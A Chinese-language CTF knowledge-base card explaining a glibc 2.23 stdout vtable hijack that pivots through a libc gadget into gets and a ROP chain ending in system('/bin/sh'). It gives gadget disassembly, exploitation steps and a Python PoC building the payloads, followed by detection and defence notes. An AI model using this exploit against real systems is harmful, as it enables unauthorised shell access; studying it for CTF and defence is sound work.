---
id: binary-pwn-heap-glibc223-stdout-vtable-hijack-libc-gadget-gets-stack-rop
title: glibc 2.23 stdout vtable 劫持做 ROP：假虚表只摆被调槽位（vtable=name-0x18 使 [rax+0x38] 指向 gadget），_IO_puts 的 call [rax+0x38] 进 libc gadget「mov rdi,rsp; call [rax+0x20]」调 gets 在栈上写 ROP 链，jz 跳过二次调用后 add rsp,0x30; pop rbx; ret 转入 system("/bin/sh")
type: scenario
domain: binary
path: binary/pwn/heap
technique: glibc223-stdout-vtable-hijack-libc-gadget-gets-stack-rop
tags:
- pwn
- fsop
- vtable
- stdout
- rop
- gets
- glibc-2.23
- stack-pivot
- libc-gadget
- ctf
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1461
  verified_at: '2026-12-21T07:17:21+08:00'
  notes: 已对照原文与截图核对；glibc 2.23 stdout vtable 劫持、_IO_puts 的 call [rax+0x38]、authnone_create-0x35 gadget 调 gets 写栈、jz 跳过二次调用后 add rsp,0x30; pop rbx; ret 转 ROP 均一致。
url: /docs/binary/pwn/heap/binary-pwn-heap-glibc223-stdout-vtable-hijack-libc-gadget-gets-stack-rop/
draft: false
kb_aliases:
- vtable 进行 ROP
- stdout 虚表 栈迁移 ROP
- _IO_puts call [rax+0x38]
- mov rdi,rsp call [rax+0x20] gadget
- gets 写栈 ROP 链
- glibc 2.23 无 vtable 校验
- authnone_create-0x35 gadget
---

# 一句话结论

glibc 2.23 没有 `_IO_vtable_check`：把 `_IO_2_1_stdout_->vtable`（stdout+0xd8）改成指向 bss 可控缓冲 `name-0x18`，`_IO_puts` 执行 `call QWORD PTR [rax+0x38]`（rax=vtable）时命中 `name+0x20` 处填的 libc gadget——`authnone_create-0x35`：`mov rdi, rsp; call qword ptr [rax+0x20]`；把 `[rax+0x20]`（即 `name+0x8`）填成 `gets`，于是 `gets(rdi=rsp)` 从标准输入往栈上写 ROP 链；回来时让 `[rsp+8]` 指向「+0x38 为 0」的地址使其走 `jz` 跳过 `call rax`，最后 `add rsp, 0x30; pop rbx; ret` 把执行流交给刚写入的 ROP（`pop rdi; "/bin/sh"; system`）。

# 原理

- **对象与偏移**：`stdout` 是 `_IO_FILE_plus`（sizeof 0xe0），最后 8 字节是 vtable（`stdout+0xd8`，类型 `struct _IO_jump_t`，0xa8 字节）。glibc 2.23 不校验 vtable 指向（2.24 才加 `_IO_vtable_check`），指向任意可控内存均可。
- **不必伪造整张虚表**：可控 `name` 缓冲只有 0x28（原文按此布置），放不下 0xa8 的 `_IO_jump_t`；但 vtable 指针不一定要指向表头——指向「偏移后的位置」，使接下来被调用的槽位恰好落在可控字节上即可。
- **触发点 `_IO_puts`**：调试调用栈显示 `puts`（`_IO_puts+165`）执行 `call QWORD PTR [rax+0x38]`（rax = stdout 的 vtable），即 `_IO_sputn` 槽（+0x38）。把 vtable 设成 `name - 0x18`：`[vtable+0x38] = [name+0x20]` → 放 gadget；`[vtable+0x20] = [name+0x08]` → 放 `gets`。
- **libc gadget（`authnone_create - 0x35`，0x12B82B 起）**：
  ```asm
  mov  rdi, rsp
  call qword ptr [rax+20h]      ; = gets(rdi=rsp)
  mov  cs:dword_3C8D9C, eax
  mov  rax, [rsp+8]
  mov  rax, [rax+38h]
  test rax, rax
  jz   loc_12B84A               ; -> add rsp, 30h; pop rbx; retn
  mov  rdi, rsp
  call rax
  loc_12B84A:
  add  rsp, 30h
  pop  rbx
  retn
  ```
- **栈上写 ROP**：`gets` 一直读到换行/EOF，可包含 `\x00`，长度由换行控制——在 `rdi = rsp` 处落下整条链。
- **回程控制**：`jz` 条件来自 `rax = [rsp+8]; rax = [rax+0x38]; if (rax==0) jz`。令 `[rsp+8] = zero_addr - 0x38`（zero_addr 指向 bss 上值为 0 的 8 字节，如 name 尾部零区），则 `jz` 成立跳过第二个 `call rax`，顺序执行 `add rsp,0x30; pop rbx; retn`：从 `rsp+0x38` 取返回地址，进入 gets 写入的 ROP。
- **为什么不用 one_gadget**：原文试过，约束在该题环境不满足；用上述 gadget + gets 的 ROP 路线更稳。

# 触发条件

- glibc 2.23（无 vtable 校验）；`stdout` 会被使用（任何 puts/fflush/printf 输出）。
- 任意写叠上 libc 泄露：能改 `_IO_2_1_stdout_->vtable`（或其低 6 字节）到可控缓冲。
- 有一块可控写缓冲（约 0x28 字节即可）存放假虚表槽；有一处地址满足 `[addr+0x38]==0`（一般 bss 零区都有）。
- 有 `gets`（或等价「往 rdi 写不定长数据」的函数）可承接 ROP。

# 利用步骤

1. leak libc（如打印 `&read` 的通道）→ 得 `_IO_2_1_stdout_+0xd8`、`gets`、`system`、`/bin/sh`、`pop rdi; ret`、gadget（`authnone_create-0x35`）地址。
2. 在 `name` 缓冲布置：`[+0]=stdout_vtable_addr`（供任意写原语当指针用）、`[+8]=gets`、`[+0x10..0x1f]` 填充、`[+0x20]=gadget`，其余填充到 0x28。
3. 任意写把 `_IO_2_1_stdout_->vtable` 改为 `name - 0x18`（对 libc 指针 strlen=6，发 6 字节即可）。
4. 触发 stdout 输出（puts/fflush）→ `call [rax+0x38]` → gadget → `gets(rsp)`：发送 ROP 链 `'a'*8 + p64(zero_addr-0x38) + cyclic(40) + p64(pop_rdi_ret) + p64(sh_addr) + p64(system)`。
5. 返回走 `jz` → `add rsp,0x30; pop rbx; ret` → `system("/bin/sh")`，得到 shell。

# PoC

```python
# 1) name 缓冲布置（vtable 假槽位）
payload  = p64(stdout_vtable_addr)          # name+0x00：任意写原语借用的指针
payload += p64(libc.symbols['gets'])        # name+0x08 = [rax+0x20] -> gets(rdi=rsp)
payload += b'b' * 0x10                      # name+0x10..0x1f 填充
payload += p64(gadget)                      # name+0x20 = [rax+0x38] -> authnone_create-0x35
payload += b'c' * (0x28 - len(payload))     # 补齐 0x28
# changename 发送 payload

# 2) 任意写：把 _IO_2_1_stdout_->vtable 改成 name - 0x18
#    6 字节部分覆写（strlen(原 libc 指针) = 6）
#    send p64(bss_name - 0x18)[:6]

# 3) 触发 _IO_puts（下一次 puts/fflush(stdout)）-> call [rax+0x38] -> gadget

# 4) gets(rsp) 读入 ROP 链
rop  = b'a' * 8
rop += p64(zero_addr - 0x38)   # [rsp+8]: 其 +0x38 处为 0 -> jz 跳过 call rax
rop += cyclic(40)              # 0x10..0x37 填充，配合 add rsp,0x30; pop rbx
rop += p64(pop_rdi_ret)        # [rsp+0x38] 返回地址
rop += p64(sh_addr)            # "/bin/sh"
rop += p64(libc.symbols['system'])
# sendline(rop) -> system("/bin/sh")
```

# 变体与关联

- [[binary-pwn-bss-pointer-array-oob-index-adjacent-name-fake-ptr-read-strlen-arbitrary-write]]：同文提供任意写与 libc 泄露的前置原语卡。
- [[binary-pwn-heap-io-file-vtable-hijack-fake-vtable-io-jump-t]]：glibc ≤2.23 vtable 劫持基础——槽位直接填 system，首参 FILE 为命令串；本卡是「槽位填 libc 代码 gadget → gets 写栈 → ROP」，不需要把 FILE 开头写成命令串。
- [[binary-pwn-heap-glibc229-writable-vtable-fclose-finish-setcontext]]、[[binary-pwn-heap-exit-unbuffer-setbuf-vtable-onegadget]]、[[binary-pwn-heap-io-str-jumps-finish-free-buffer-system]]：2.24+ 校验绕过/其他 FSOP 变体。
- 该 `mov rdi, rsp; call [rax+0x20]` 型 gadget 的复用点：只要能控 rax（如 vtable 劫持、函数指针槽），`[rax+0x20]` 指向读输入函数（gets/read）即可把栈变成可控区，再借后随的 `add rsp,0x30; ...; ret` 转 ROP。
- 变体：槽位换 `_IO_puts` 之外同样 +0x38 的 `__xsputn` 路径；用 `read` 替代 gets 时需控制 rsi/rdx；无 `gets` 时找其他 `call [rax+0x20]` 可用的函数。

# 检测与防御

- 升级 glibc ≥ 2.24（启用 `_IO_vtable_check`，vtable 必须落在 `__libc_IO_vtables` 段）；2.35+ 配合 `_IO_vtable_check` 强化。
- 检测：`_IO_2_1_stdout_` 等 FILE 结构的 vtable 指针被改写为指向 libc 外（bss/堆）地址；进程在 `_IO_puts` 的 `call [rax+0x38]` 处崩溃或跳到非法地址；在错误日志里观察 stdout FILE struct 变化。
- 防御：任意写/越界索引类前置漏洞及时修复；开启 PIE 与全 RELRO（提高利用门槛）；对 stdout 等 libc 全局对象的完整性做防护（如 `-z now`、`_IO_vtable_check` 已提供）。
